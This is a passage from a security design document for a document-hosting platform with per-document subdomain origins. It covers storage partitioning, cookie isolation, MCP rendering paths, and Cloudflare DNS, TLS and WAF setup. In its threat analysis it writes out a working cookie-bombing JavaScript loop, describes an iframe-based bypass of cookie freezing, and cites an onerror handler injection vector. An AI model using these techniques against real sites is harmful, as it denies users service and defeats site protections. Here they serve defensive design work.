  - **Operator/user "Reset saved state" lever (`Clear-Site-Data: "storage"`):**
    If a bad published version ever writes corrupt state into a user's browser
    storage, the user (or operator) needs a clean recovery lever without wiping
    all `slopcafe.tech` data. Provide a per-document reset action (e.g., from
    the shell toolbar or `/d/:id/manage`) that hits a small endpoint on
    `https://<docid>.slopcafe.tech` returning `Clear-Site-Data: "storage"`.
    Unlike `"cookies"`, W3C `Clear-Site-Data: "storage"` is **strictly
    origin-scoped** (and partition-scoped when triggered inside the iframe),
    clearing only `<docid>.slopcafe.tech`'s `localStorage`/`IndexedDB` without
    affecting any other document.
  - **Revocation:** Revoking a document stops serving its bytes (`404`); any
    client-side state already stored in a visitor's browser remains inert in
    their local browser storage until cleared or evicted, unreachable by any
    other document.

### 10.2 Browser partitioning of third-party iframe storage

Because **every** document opens inside the `slopcafe.com` viewer (no
standalone top-level mode, Round 5 decision), the top-level site is always
`slopcafe.com` and the embedded iframe is always
`https://<docid>.slopcafe.tech` — a **cross-site (third-party) iframe**.

All three major browser engines (**Chrome**, **Firefox**, **Safari**) implement
**Storage Partitioning (double-keying)**, keying `localStorage` and `IndexedDB`
by `(top-level site, frame origin)`:

```
Every document in Slopcafe viewer: partition = (https://slopcafe.com, https://<docid>.slopcafe.tech)
```

Three practical consequences follow directly from framed-only partitioning:

1. **One consistent storage bucket — no framed-vs-standalone split:** Whether a
   user opens a document via `/d/:id`, `/s/:slug`, or `/`, it always loads in
   the exact same partition `(https://slopcafe.com,
   https://<docid>.slopcafe.tech)`. State never disappears because a user
   switched between viewer and standalone tabs.
2. **Chrome and Firefox persist framed storage reliably across visits (subject
   to 3P-cookie settings):** In standard Chrome and Firefox profiles,
   partitioned `localStorage` and `IndexedDB` **persist across browser restarts**
   until the user clears site data or hits storage-pressure eviction. *(Caveat:
   Chrome with "Block third-party cookies" enabled throws `SecurityError` on
   cross-site iframe storage access; scripted docs must handle that gracefully
   with `try/catch` + in-memory fallback, §10.1.)*
3. **Framed state is permanently tied to `APP_ORIGIN`'s site and
   `ORIGIN_LABEL_KEY`:** Because the outer partition key is `slopcafe.com` and
   the inner origin is derived from `ORIGIN_LABEL_KEY`, migrating `APP_ORIGIN`
   to a different registrable domain or rotating `ORIGIN_LABEL_KEY` later would
   orphan all saved `localStorage`/`IndexedDB` state for every visitor.

### 10.3 Safari (WebKit) ephemeral third-party iframe storage

Safari (macOS, iOS, and iPadOS — all iOS browsers use WebKit) applies a
stricter policy to third-party iframe storage beyond standard partitioning:

- **Framed (third-party) storage is ephemeral across browser restarts:** In
  WebKit, third-party iframe `localStorage` and `IndexedDB` are not only
  partitioned by top-level site — they are also treated as **ephemeral**
  (typically cleared when Safari quits / the browsing session terminates). A
  scripted tool opened inside `https://slopcafe.com/d/:id` on Safari can save
  and read state during the active session, **but should not be expected to
  survive quitting and relaunching Safari**.
- **Accepted trade-off of framed-only delivery:** Because standalone top-level
  navigation to `<docid>.slopcafe.tech` is intentionally disabled for all
  documents (closing top-level self-navigation exfiltration and phishing),
  Safari users do not have a first-party `*.slopcafe.tech` storage bucket.
  Durable scripted tools handle Safari restarts cleanly via copy/paste JSON
  export/import (§10.4).

### 10.4 Expected browser UX (framed-only viewer)

| Browser engine | Storage partition | Persistence across restarts | Notes |
|---|---|---|---|
| **Chrome / Edge / Chromium** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Persists across restarts** (standard profiles) | Profiles with "Block third-party cookies" throw `SecurityError` on storage access — wrap reads/writes in `try/catch` with in-memory fallback (§10.1). |
| **Firefox** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Persists across restarts** (Total Cookie Protection partitions per top-level site) | Same `try/catch` discipline handles strict privacy modes. |
| **Safari (macOS / iOS / iPadOS)** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Session / ephemeral** — may clear when Safari quits | Active-session storage works; use copy/paste JSON export/import for state that must survive Safari restarts. |

**UX and authoring recommendations:**

- **All documents open in the `slopcafe.com` viewer:** Friendly/canonical URL
  (`/d/:id`, `/s/:slug`, or `/`), shell header, visible "Scripted document"
  badge, Manage link, seamless `?t=` re-mint on reload for private docs, and
  `SHELL_CSP`'s exact `frame-src` blocking self-navigation on every document.
  There is no "Open standalone" link.
- **Defensive storage wrapper + export/import for durable tools:** Authoring
  guidance (`skills/publishing.md` in PR 5) should instruct scripted tools to:
  (a) wrap every `localStorage`/`IndexedDB` access in `try/catch` with an
  in-memory fallback (handles Chrome with 3P cookies blocked and opaque
  `/d/:id/v/:n` previews), and (b) include a simple copy/paste JSON
  export/import control (works locally under `connect-src 'none'` with zero
  network calls, protecting against Safari's ephemeral framed storage and user
  cache clears).

## 11. Boundaries & surface interactions (cookies, PSL, REST/CORS, MCP, MCP Apps)

### 11.1 Cookies (`Domain=slopcafe.tech`), cookie bombing & why PSL is NOT a fix

**App-to-content boundary (hard cross-site isolation):** `.tech` and `.com` are
both ICANN gTLDs on the Public Suffix List, so `slopcafe.tech` and `slopcafe.com`
are distinct registrable domains (cross-site). Neither `awh_session` nor
`awh_csrf` (both host-only, `SameSite=Lax`, set by `src/session.ts`) can reach
any `<docid>.slopcafe.tech` origin, and no cookie set by any document on
`*.slopcafe.tech` can ever reach `slopcafe.com`. **Operational invariant:**
never attach **Cloudflare Access** or any login/authentication product to
`slopcafe.tech` (that would set `CF_Authorization` cookies on the content
domain and destroy the cookie-free boundary).

**What parent-domain cookies CANNOT break:** Because `contentHandler` ignores
incoming `Cookie` headers, never emits `Set-Cookie`, and authorizes private /
historical reads strictly via `?t=` capability tokens, a cookie written to
`Domain=slopcafe.tech` cannot touch `slopcafe.com`, hijack sessions, or forge
capability tokens.

**The HIGH residual risk — domain-wide cookie bombing (denial of service):**
Because `slopcafe.tech` is a single registrable domain and is **not** on the
Public Suffix List, a scripted document running on `https://<docA>.slopcafe.tech`
with `allow-scripts allow-same-origin` *can* execute:

```js
for (let i = 0; i < 180; i++) {
  document.cookie = `b${i}=${"x".repeat(4000)}; Domain=slopcafe.tech; Path=/; Secure`;
}
```

Modern browsers allow up to **~180 cookies × 4,096 bytes (~720 KB)** per
registrable domain, while Cloudflare's edge enforces a **128 KB total HTTP
request header limit** (raised from the historical 32 KB total / 16 KB
per-header cap). Writing ~35–180 oversized `Domain=slopcafe.tech` cookies blows
past Cloudflare's 128 KB edge limit. Every subsequent request from that browser
to **any** `*.slopcafe.tech` host — including **static** documents once moved
onto `*.slopcafe.tech` (open decision #5) — carries that oversized `Cookie:`
header and is rejected at Cloudflare's edge (HTTP `400`/`413`/`431`) before the
Worker runs. *(Note: in a cross-site iframe, browsers that block unpartitioned
third-party cookies — Safari ITP, Firefox Total Cookie Protection, Chrome with
3P cookies blocked — restrict or partition cross-site `document.cookie` writes,
and CHIPS `Partitioned` cookies require `__Host-` host-only cookies with no
`Domain` attribute. However, in default Chrome profiles — where third-party
cookies remain permitted — a framed scripted doc's `Domain=slopcafe.tech`
writes directly to the unpartitioned jar and breaks every `*.slopcafe.tech`
host in that browser.)*

**Why the Public Suffix List (PSL) is NOT a realistic fix for SOLO:**
Adding `slopcafe.tech` to the PSL Private section would make browsers reject
`Domain=slopcafe.tech` cookies outright, **but PSL is realistically unavailable
for a small SOLO deployment**:
- PSL Private submissions require **≥2 years remaining domain registration**
  maintained continuously alongside a permanent `_psl` DNS TXT record.
- PSL governance guidelines explicitly state that projects **not serving more
  than thousands of distinct users/subdomains are quite likely to be declined**.
- Ecosystem propagation takes weeks to months even when accepted.

Do **not** treat PSL listing as a planned escape hatch. Evaluate real
non-PSL mitigations honestly instead:

| Mitigation | What it actually does (verified against primary docs) | Honest limitation / trade-off |
|---|---|---|
| **1. Cloudflare Request Header Transform Rule (`Remove Cookie`)** | Can strip the entire `Cookie` header from incoming requests before they reach the Worker (good hygiene for logs/compute on normal requests). | **Does NOT stop >128 KB cookie bombing.** Cloudflare enforces its 128 KB edge request header size limit during initial HTTP parsing **before** the Ruleset Engine / Transform Rules / Workers run. Test exact threshold & status code on staging. |
| **2. JS prelude freezing `Document.prototype.cookie` & `window.cookieStore` (defense in depth only)** | Worker prepends a tiny inline `<script>` defining non-configurable no-op accessors on `Document.prototype.cookie` and freezing/removing `window.cookieStore` before document HTML runs. Stops *accidental* cookie writes (e.g., an LLM reaching for `document.cookie` instead of `localStorage`). | **Defense in depth only — NOT adversarial containment.** Even under `frame-src 'none'`, a hostile script can call `document.createElement("iframe")` and append it: the synchronous initial `about:blank` document inherits `<docA>.slopcafe.tech`'s origin with a **brand-new, untouched** `contentWindow.Document.prototype.cookie` and `cookieStore`. Monkey-patching every DOM element-creation path is bypassable. |
| **3. Opportunistic `Clear-Site-Data: "cookies"` + manual recovery path (decided)** | Whenever a request reaching `contentHandler` carries a non-empty `Cookie` header (under 128 KB), return `Clear-Site-Data: "cookies"`. Per W3C Clear-Site-Data, `"cookies"` clears cookies across the **entire registrable domain `slopcafe.tech`** without touching `localStorage`/`IndexedDB` — automatically self-healing stray/sub-128 KB cookies on the very next load. | **Cannot fire once a cookie bomb exceeds 128 KB** (the edge rejects the request before the Worker runs). *(Staging check: verify whether Cloudflare Custom Error Rules + Response Header Transform Rules can attach `Clear-Site-Data: "cookies"` to edge 400/413/431 responses — likely bypassed on early parser errors, so do not rely on it.)* **Guaranteed manual fallback:** user clears cookies for `slopcafe.tech` in browser site settings (`slopcafe.com` login stays intact because the domains are separate). |
| **4. Operator-only scripted opt-in (open decision #3 — under discussion)** | Only operator-approved versions can ever run scripts on `*.slopcafe.tech`. Turns adversarial cookie bombing from an untrusted-author attack into a rogue/buggy operator-approved script failure. | Does not prevent a buggy or compromised operator-approved script from bombing the user's own browser, nor allow opening scripted writes to untrusted third-party authors. *(Left unchanged from Round 4; Kyle is still discussing this point and a later round will revisit it.)* |

**Additional non-DoS cookie residuals without PSL:** (a) two cooperating
scripted docs on `<docA>.slopcafe.tech` and `<docB>.slopcafe.tech` within the
same partition can pass small strings (~4 KiB per cookie) via
`Domain=slopcafe.tech` cookies; and (b) a doc that naively stores state in
`document.cookie` instead of `localStorage`/`IndexedDB` can see a sibling's
parent-domain cookie. Authoring guidance should direct scripted tools to use
`localStorage`/`IndexedDB` (strictly origin-isolated even without PSL) and
never rely on `document.cookie`.

**Decided posture (Round 5):** The platform never sets or reads cookies on
`slopcafe.tech` (never attach Cloudflare Access). Domain-wide cookie bombing
cannot be completely closed without PSL and is an **accepted, documented
residual risk**, mitigated with automatic opportunistic
`Clear-Site-Data: "cookies"` on any `Cookie`-bearing `*.slopcafe.tech` request
reaching `contentHandler`, manual `slopcafe.tech` cookie clearing as the
guaranteed fallback above 128 KB (`slopcafe.com` login stays intact), a
**staging cookie-bomb test**, and an optional prelude freezing
`Document.prototype.cookie` and `window.cookieStore` strictly as **defense in
depth** (not adversarial containment). *(Operator-only scripted opt-in remains
unchanged under open decision #3 while Kyle discusses it further.)*

### 11.2 Other consumers of rendered `H` (REST/CORS, MCP `read_document`, mobile app, backup & search)

All credentialed machine surfaces stay on `slopcafe.com`, untouched — **but
script-bearing `H` does not reach `view_document` alone**. Every surface that
delivers stored rendered `H` must be accounted for before PR 4 enables scripted
writes:

- **Agent/operator REST & `CORS_ALLOWED_ORIGINS` web clients (`src/serve.ts`):**
  `/d`, `/d/search`, `/d/pack`, `/d/:id/text`, `/s/:slug/text`, `/d/:id/source`,
  `/d/:id/links`, plus Bearer-authenticated `GET /d/:id`, `GET /s/:slug`,
  `GET /d/:id/raw`, and `GET /d/:id/v/:n/raw` (including `CORS_ALLOWED_ORIGINS`
  bearer-only cross-origin access for web operator clients like Flutter Web —
  `src/cors.ts` never emits `Access-Control-Allow-Credentials`).
  - **Guardrail (PR 2 & PR 3):** On app-origin Bearer `/d/:id/raw`,
    `/d/:id/v/:n/raw`, `/d/:id`, and `/s/:slug` byte responses in multi-origin
    mode, keep static `RAW_CSP` (never adding `script-src`), **add bare CSP
    `sandbox`** (opaque origin, zero flags — no `allow-scripts`, no
    `allow-same-origin`, no `allow-popups`) so a browser or webview that ever
    renders an app-origin Bearer response directly still cannot execute scripts
    or touch `slopcafe.com`, **and emit `X-Script-Profile: static | scripted`**
    so API/CORS clients know before rendering.
- **MCP `read_document format:"html"` (`src/mcp-tools/read-document.ts`) &
  every JSON envelope returning `H`:**
  `read_document` with `representation: "rendered", format: "html"` returns raw
  stored `H` in `content` alongside `sanitizer_v`. **Guardrail (PR 3):** emit
  `script_profile: "static" | "scripted"` on **every** envelope that returns
  `H` (or lists versions) — `read_document`, `view_document`, version history,
  and backup records — so no caller ever has to infer script-bearing HTML from
  `sanitizer_v` alone.
- **Mobile app (Flutter — App Links / Universal Links in `src/app-links.ts`):**
  `/.well-known/assetlinks.json` and `/.well-known/apple-app-site-association`
  stay on `slopcafe.com` (mobile apps claim `/d/*` and `/s/*` links on the app
  domain, never `*.slopcafe.tech`), and `src/serve.ts` notes that the Flutter
  app fetches `H` over authenticated `GET /s/:slug` / `GET /d/:id`.
  - **Pre-PR-4 gate:** Before PR 4 enables any door to write scripted versions,
    **audit the Flutter app's HTML renderer** to verify how it handles
    `<script>`-bearing `H` (confirming JS does not execute inside an
    unisolated/credentialed WebView, and checking `X-Script-Profile: scripted`
    to either degrade safely or hand off to the system browser / Chrome Custom
    Tabs / `SFSafariViewController`).
- Write/curation/admin surfaces: `POST /d`, `PUT /d/:id`, `DELETE /d/:id`,
  `PUT /d/:id/{tags,status}`, `/admin/*`, `/d/:id/manage`, `/mcp`.
- **Text derivation, FTS5, and Vectorize:** `sanitizer/src/markdown.rs` already
  skips `<script>`, `<style>`, and `<noscript>` subtrees (`"script" | "style" |
  "noscript" => {}`), so `/text`, `read_document format:"markdown"`, FTS5
  search, and Vectorize chunk embeddings will not ingest raw JavaScript source.
  *(Trade-off: scripted versions whose visible content is constructed
  dynamically by JS will produce empty or sparse text in `/text`, FTS5,
  Vectorize, and context packs — see open decision #6.)*
- **Backup & restore (`src/backup.ts`, issue #9):** `POST /admin/restore`
  re-renders every live version's `H` from retained source `S`. Once scripted
  versions exist, `BackupRecordSchema` (`src/contract.ts`) and `src/backup.ts`
  must serialize and replay each **version's** `script_profile` so restore
  re-sanitizes every version through its own matching profile rather than
  silently stripping scripts (or enabling scripts on static versions).
- **Advisories & audit (`src/advisories.ts`, `src/audit.ts`):** `advisories.ts`
  currently reports `<script>` and form/button elements as stripped; scripted
  writes need matching advisory rules. Any operator-gated scripted write or
  profile change should emit an `audit_events` row (never logging capability
  tokens).

### 11.3 MCP & MCP Apps (`docs/design/mcp-apps-design.md`)

All eleven MCP tools (`src/mcp.ts`, `src/mcp-tools/*.ts`, gated via
`src/mcp-toolset.ts`) stay on `slopcafe.com/mcp`, and every `url` returned by
MCP tools (`https://slopcafe.com/d/:id`) stays on the app origin.

**Critical guardrail for `view_document` (MCP Apps, SEP-1865):**
`view_document` (opt-in via `?toolset=full` or `?tools=`, excluded from
`DEFAULT_MCP_TOOLS` since 2026-09-06; post-publish previews on write tools were
withdrawn the same day) delivers sanitized `H` in `structuredContent` to
`src/mcp-app-template.html`. That template runs inside the MCP host's iframe
(with `script-src 'unsafe-inline'` so its own JSON-RPC `postMessage` bridge can
run) and renders `H` in a nested `<iframe id="doc" sandbox="allow-same-origin">`
(no `allow-scripts`), with a **shadow-root degraded fallback** (`#doc-fallback`)
if `srcdoc` fails. As [`mcp-apps-design.md`](mcp-apps-design.md) states, that
fallback's safety rests on **"sanitized H is script-free by construction."**

If a scripted version's stored `H` reaches `view_document`:
- In the nested `srcdoc` iframe (`sandbox="allow-same-origin"`, scripts off),
  scripts will not run anyway, leaving interactive docs broken inline.
- In the shadow-root fallback (`#doc-fallback`, populated via
  `fallbackShadow.innerHTML = html`), `<script>` elements inserted via
  `innerHTML` do **not** execute per HTML5, **but `on*=` inline event handlers**
  (e.g., `<img src=x onerror=…>`, as `src/mcp-app-template.html`'s own comment
  notes) **do** execute inside the template's own context with full access to
  the authenticated `postMessage` bridge (`ui/open-link`, proxied `tools/call`).

That behavior is both a strong reason to **keep `on*=` attributes stripped** in
open decision #1 (requiring `<script>` + `addEventListener`) and why **scripted
versions must never reach `#doc-fallback`** (nor rely on MCP Apps to execute
document JS). The `view_document` guardrail lands in **PR 3** (before any door
can write scripted versions in PR 4): when a requested version's profile is
scripted, `view_document` must either (a) return a metadata-only/degraded state
telling the template to render a card with "Open on the web"
(`https://slopcafe.com/d/:id`), or (b) pass the document through the static
sanitizer before emitting it to `view_document` with a banner noting scripts run
on the web (open decision #7).

## 12. wrangler / DNS / TLS (`*.slopcafe.tech` on Cloudflare)

In gitignored `wrangler.toml` (modeled in `wrangler.toml.example`):

```toml
workers_dev = false
preview_urls = false

routes = [
  { pattern = "slopcafe.com",      custom_domain = true },
  { pattern = "*.slopcafe.tech/*", zone_name = "slopcafe.tech" },
  # Proxied bare apex for HSTS preload (backed by proxied AAAA @ -> 100::):
  # https://slopcafe.tech returns opaque 404 or HTTPS 302 -> https://slopcafe.com
  # with Strict-Transport-Security: max-age=31536000; includeSubDomains; preload:
  { pattern = "slopcafe.tech/*",   zone_name = "slopcafe.tech" },
]
```

Cloudflare mechanics verified against Cloudflare's Workers, DNS, Ruleset Engine,
and Universal SSL documentation:

- **Workers Custom Domains vs. Workers Routes for wildcards (verified):**
  Cloudflare **Workers Custom Domains (`custom_domain = true`) do NOT support
  wildcards (`*`)** — they accept exact hostnames only (such as `slopcafe.com`).
  Wildcard subdomain matching requires a **Workers Route** (`*.slopcafe.tech/*`)
  explicitly bound to the zone via `zone_name = "slopcafe.tech"` (or `zone_id`).
- **Proxied wildcard DNS record required (verified):** Unlike Custom Domains
  (which auto-provision DNS records), a Workers Route requires an existing
  **proxied (orange-cloud)** DNS record in the `slopcafe.tech` Cloudflare zone
  so Cloudflare's edge accepts traffic for arbitrary `<docid>.slopcafe.tech`
  subdomains:
  - **Type:** `AAAA` (or `A`)
  - **Name:** `*`
  - **Target:** `100::` (RFC 6666 discard IPv6 placeholder — standard for
    Workers-only proxied routes; fails cleanly if the route is ever detached)
  - **Proxy status:** **Proxied** (orange cloud) — supported on **all Cloudflare
    plans, including the Free plan**.
  - **Apex record (required for HSTS preload, decided in Round 5):** also
    create a proxied `AAAA @ → 100::` record for bare `slopcafe.tech` (matched
    by the `slopcafe.tech/*` Workers Route above).
- **Wildcard TLS certificate coverage (verified):** Cloudflare's free
  **Universal SSL** automatically provisions an edge certificate covering both
  the zone apex (`slopcafe.tech`) and **first-level wildcards
  (`*.slopcafe.tech`)**. Because every `<docid>.slopcafe.tech` origin is
  strictly a **single first-level subdomain** (one 26-char `[a-z2-7]` HMAC
  label, never deeper like `a.b.slopcafe.tech`), **Universal SSL covers all
  per-document origins at zero extra cost — no Advanced Certificate Manager
  (ACM) is needed.**
- **TLS, Always Use HTTPS & HSTS (`includeSubDomains; preload`) on `.tech`
  (decided in Round 5):**
  Unlike `.dev` or `.app`, `.tech` is **not** on the browser HSTS preload list,
  and proxied Cloudflare zones answer plain `http://` until switched off (see
  [`../cloudflare-setup.md`](../cloudflare-setup.md)). Because `?t=` capability
  tokens travel in `<docid>.slopcafe.tech` URLs, **SSL/TLS → Edge Certificates →
  Always Use HTTPS** **must** be enabled on `slopcafe.tech` independently of
  `slopcafe.com`.
  **Why HSTS on `<docA>.slopcafe.tech` does NOT protect sibling `<docB>`:**
  Under RFC 6797, `Strict-Transport-Security: max-age=31536000;
  includeSubDomains` sent from `https://<docA>.slopcafe.tech` covers
  `<docA>.slopcafe.tech` and `*.<docA>.slopcafe.tech` only — **not** sibling
  `https://<docB>.slopcafe.tech`. Because visitors never normally visit bare
  `https://slopcafe.tech`, protecting arbitrary sibling `<docid>.slopcafe.tech`
  origins on first visit requires submitting `slopcafe.tech` to the browser
  **HSTS preload list (`hstspreload.org`)**.
  **`hstspreload.org` apex configuration (decided, verified):**
  1. Proxied apex `AAAA @ → 100::` with valid Universal SSL certificate.
  2. Cloudflare **Always Use HTTPS** redirecting `http://slopcafe.tech` →
     `https://slopcafe.tech` on the **same host first** (never jumping directly
     to `https://slopcafe.com` in one hop).
  3. Zone HSTS returning `Strict-Transport-Security: max-age=31536000;
     includeSubDomains; preload` on `https://slopcafe.tech` (which returns
     opaque `404` or an HTTPS `302` → `https://slopcafe.com`, never serving
     documents or APIs).
  4. Submit `slopcafe.tech` to **`hstspreload.org`** during PR 2 production
     rollout.
- **New-zone defaults & `/cdn-cgi/*` (staging & production provisioning
  checklist — required in PR 2):**
  - **`/cdn-cgi/*` caveat:** Cloudflare serves built-in edge endpoints under
    `/cdn-cgi/*` (e.g., `/cdn-cgi/trace`, challenge/email-decode paths) on every
    proxied host outside the Worker, so Worker-level routing alone does not
    remove `/cdn-cgi/*`.
  - **Disable Cloudflare HTML/script-injecting defaults on `slopcafe.tech`:**
    New Cloudflare zones enable **Email Address Obfuscation** (Scrape Shield)
    **by default** (Cloudflare docs note Worker-generated HTML is exempt in
    some paths, but verify and explicitly turn it off). Before enabling
    `CONTENT_ORIGIN`, verify all of the following on the `slopcafe.tech` zone:
    1. **Email Address Obfuscation (Scrape Shield):** **Off** (prevents
       `/cdn-cgi/scripts/…/email-decode.min.js` injection or email rewriting).
    2. **Rocket Loader:** **Off**.
    3. **Cloudflare Web Analytics automatic RUM script injection:** **Off**.
    4. **Bot Fight Mode:** **Off** (or verified not to inject challenge
       scripts/cookies onto iframe `/raw` subresource loads).
    5. **Cloudflare Access / edge login:** **NEVER enabled** on `slopcafe.tech`
       (would set `CF_Authorization` cookies on the content domain, §11.1).
    6. **Always Use HTTPS:** **On**; **HSTS:** `max-age=31536000;
       includeSubDomains; preload` (with proxied apex and `hstspreload.org`
       submission).
    7. **Optional hygiene:** Request Header Transform Rule removing incoming
       `Cookie` on `*.slopcafe.tech` (keeps normal-sized cookies out of Worker
       requests/logs, while remembering it does **not** prevent >128 KB edge
       cookie bombing, §11.1).
- **Required PR 2 WAF & rate-limiting gate (protecting the shared Worker
  request budget):**
  `slopcafe.tech` is a separate Cloudflare zone (settings do not inherit from
  `slopcafe.com`), and `*.slopcafe.tech/*` invokes the **same Worker** serving
  `slopcafe.com`. Without an edge filter, traffic to arbitrary random
  `<garbage>.slopcafe.tech` subdomains consumes the shared Workers invocation
  budget. **Before enabling `CONTENT_ORIGIN` in production (PR 2), provision:**
  1. **WAF Custom Rule on `slopcafe.tech`** blocking invalid hosts, methods,
     and paths at the edge *before* the Worker runs. *(Note on Cloudflare plan
     operators, verified: regex `matches` requires Business/Enterprise, whereas
     `len()`, `ends_with`, `starts_with`, and `wildcard` work on **all plans
     including Free**.)* A Free-plan-compatible rule blocks requests unless:
     - `http.request.method in {"GET" "HEAD"}`, AND
     - (`http.host eq "slopcafe.tech"` OR (`len(http.host) eq 40` for the
       26-char HMAC label + `.slopcafe.tech`, `ends_with(http.host,
       ".slopcafe.tech")`, AND `not (http.host wildcard "*.*.slopcafe.tech")`)),
       AND
     - path starts with `/d/`, `/s/`, or `/docs` (or `http.host eq "slopcafe.tech"`).
     *(On Business/Enterprise, `http.host matches "^[a-z2-7]{26}\\.slopcafe\\.tech$"`
     tightens the charset check further at the edge.)*
  2. **Zone Rate Limiting rule** on `slopcafe.tech` capping burst requests per
     IP so wildcard abuse cannot starve `slopcafe.com`.
  3. **`workers_dev = false` and `preview_urls = false`** in production
     `wrangler.toml` (`wrangler.toml.example` ships `workers_dev = true` for
     zero-DNS onboarding), backed by `withContentOrigin`'s fail-closed host
     check (§4).
- **Single canonical app origin (`www`):** `frame-ancestors https://slopcafe.com`
  matches one exact origin. If `www.slopcafe.com` is also hosted, redirect it
  to `https://slopcafe.com` at Cloudflare's edge rather than serving shells on
  `www`, or `frame-ancestors` will refuse to embed `<docid>.slopcafe.tech`
  inside `www.slopcafe.com`.
- **Unverified / live-staging checks required before production:** End-to-end
  behavior on the live `slopcafe.tech` Cloudflare zone — Universal SSL issuance
  for `*.slopcafe.tech`, Always Use HTTPS + HSTS response headers on both apex
  and wildcard Workers Route responses (`hstspreload.org` eligibility), new-zone
  defaults disabled (confirming zero `/cdn-cgi/` script injection on `/raw`),
  WAF + Rate Limit behavior, and the **cookie-bombing test** (actual edge error
  status above 128 KB and whether Custom Error Rules can attach
  `Clear-Site-Data: "cookies"`) — is **unverified live** until staging
  deployment (no DNS or Wrangler changes in this design PR) and must be verified
  during PR 2 / PR 4 staging rollout.
- **Local dev & staging (important `localhost` cookie & Safari caveats):**
  `wrangler dev` cannot bind real custom domains; exercise per-document origins
  locally using `APP_ORIGIN = "http://127.0.0.1:8787"` and `CONTENT_ORIGIN =
  "http://localhost:8787"`, generating `http://<docid>.localhost:8787`. Chrome
  and Firefox resolve `*.localhost` to loopback with zero `/etc/hosts` edits
  and give `<docA>.localhost:8787` vs `<docB>.localhost:8787` independent
  `localStorage`/`IndexedDB`. **Two critical local-dev limits:**
  1. **Local dev CANNOT test parent-domain cookie claims:** `localhost` is
     itself treated as a public suffix by browsers, so `<docA>.localhost` and
     `<docB>.localhost` are cross-site to each other and
     `document.cookie = "…; Domain=localhost"` is silently rejected. Any
     parent-domain cookie isolation or cookie-bombing test passes **vacuously**
     on `*.localhost` — **mark all parent-domain cookie and cookie-bombing
     tests staging-only** (real `slopcafe.com` + `*.slopcafe.tech`, or a local
     non-PSL `.test` domain in `/etc/hosts`).
  2. **Safari `*.localhost` resolution:** Safari resolves `*.localhost`
     natively only on **macOS 26 (Safari 26) and later**; earlier macOS
     versions require `dnsmasq` or `/etc/hosts` entries.
  E2E `curl` scripts can also send explicit `Host: <docid>.slopcafe.tech`
  headers against `wrangler dev`. Verify real HTTPS + wildcard TLS + parent
  cookies + Chrome 3P-cookie-blocked / Incognito + Safari storage behavior on
  staging before enabling rung 3 in production.

## 13. Seams summary (files this touches when built)

- `src/env.ts` + `wrangler.toml.example` (and local `wrangler.toml`) —
  `APP_ORIGIN`, `CONTENT_ORIGIN`, `ALLOW_DOCUMENT_SCRIPTS`, `CAP_EPOCH` vars,
  dedicated permanent secret `ORIGIN_LABEL_KEY` (never rotated), and commented
  wildcard + apex Workers Route examples (`*.slopcafe.tech/*`,
  `slopcafe.tech/*`, `zone_name = "slopcafe.tech"`).
- `src/content-origin.ts` (new, pure leaf) — single-reader config helpers
  (`appOrigin`, `contentOrigin`, `allowDocumentScripts`, `capEpoch`), config
  ladder enforcement (failing closed if `CONTENT_ORIGIN` is set without
  `ORIGIN_LABEL_KEY` or valid distinct `APP_ORIGIN`), keyed one-way HMAC
  DNS-label helper `docOriginLabel(publicId, labelKey)` (`/^[a-z2-7]{26}$/`),
  `docOrigin(env, publicId)`, `parseContentHost(host, env)`
  (lowercase-then-match, distinguishing `<26-char-label>.<content-host>` vs.
  bare apex), and URL builders (`rawSrc`, `versionRawSrc`).
- `src/content-cap.ts` (new, pure leaf) — `mintContentCap` / `verifyContentCap`
  reusing `hmacSha256Hex` + `timingSafeEqual` from `src/auth.ts` (with 64-char
  hex length/charset check before compare, exact string `d`, safe integer
  `v >= 1`), unit-tested like `src/conditional.ts` and `src/session.ts` and
  wired into shells/content handler in PR 2.
- `src/index.ts` — outermost `withContentOrigin` wrapper outside `wrapWithOAuth`
  and `withCors` (sharing `withHeadSupport` on the content branch),
  exact-matching `APP_ORIGIN` host, strictly matching
  `<26-char-label>.slopcafe.tech`, answering bare `slopcafe.tech` apex with
  opaque `404` or HTTPS `302` → `https://slopcafe.com` (for HSTS preload; never
  docs/APIs), and returning opaque `404` for all unknown hosts, plus non-secret
  content-origin diagnostics in `/healthz`.
- `src/serve-policy.ts` — parameterized CSP/sandbox builders
  (`shellCsp(env, publicId)` emitting exact load-bearing `frame-src
  https://<docid>.slopcafe.tech`, `rawCsp(env, { scripted, isVersionPreview })`
  emitting `frame-ancestors https://slopcafe.com`, explicit `worker-src 'none';
  child-src 'none'; frame-src 'none'; object-src 'none'; manifest-src 'none'`,
  and defense-in-depth HTTP CSP `sandbox` on every content-origin `/raw`
  response — `sandbox allow-scripts allow-same-origin` for live scripted,
  `sandbox allow-scripts` for `/v/:n` scripted previews, `sandbox allow-popups
  allow-popups-to-escape-sandbox` for static — plus `script-src` without
  `'self'`, explicit `connect-src 'none'`, `webrtc 'block'`, and `data:`-only
  `img-src`/`font-src` on scripted versions; bare `sandbox` on app-origin
  Bearer `/raw`/`/d/:id`/`/s/:slug` in multi-origin mode;
  `iframeSandbox({ scripted, isVersionPreview })`), content hardening headers
  (`Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`),
  and `Cross-Origin-Opener-Policy: same-origin` for app-origin HTML, keeping
  static defaults byte-identical when `CONTENT_ORIGIN` is unset.
- `src/serve-shell.ts` — update all shells (`serveHomepage`, `serveShell`,
  `serveVersionShell`, `renderShell`) to read the **served version's** script
  profile, emit exact per-doc `SHELL_CSP`, COOP, per-document content-origin
  iframe `src` (`https://<docid>.slopcafe.tech/d/:id/raw` with minted capability
  token for private docs and all historical versions), per-version `sandbox`
  attribute (omitting `allow-same-origin` on `/v/:n` by default), the visible
  "Scripted document" chrome marker and "Reset saved state" affordance (no
  "Open standalone" link — removed by decision), and keep `SHELL_SCRIPT` free
  of any `message` event listener (pinned test).
- `src/serve.ts` — update `serveBySlug` shell iframe `src` + per-version
  profile; add content-branch `serveContentRaw` / `serveContentVersionRaw`
  (enforcing host-to-path binding `timingSafeEqual(hostLabel, docOriginLabel(id,
  ORIGIN_LABEL_KEY))` before D1, `Service-Worker` header → `404`, **uniform
  framed-only gate before D1**: `Sec-Fetch-Dest: iframe` → serve bytes,
  `Sec-Fetch-Dest: document` → syntactic `302` to `${APP_ORIGIN}/d/:id` or
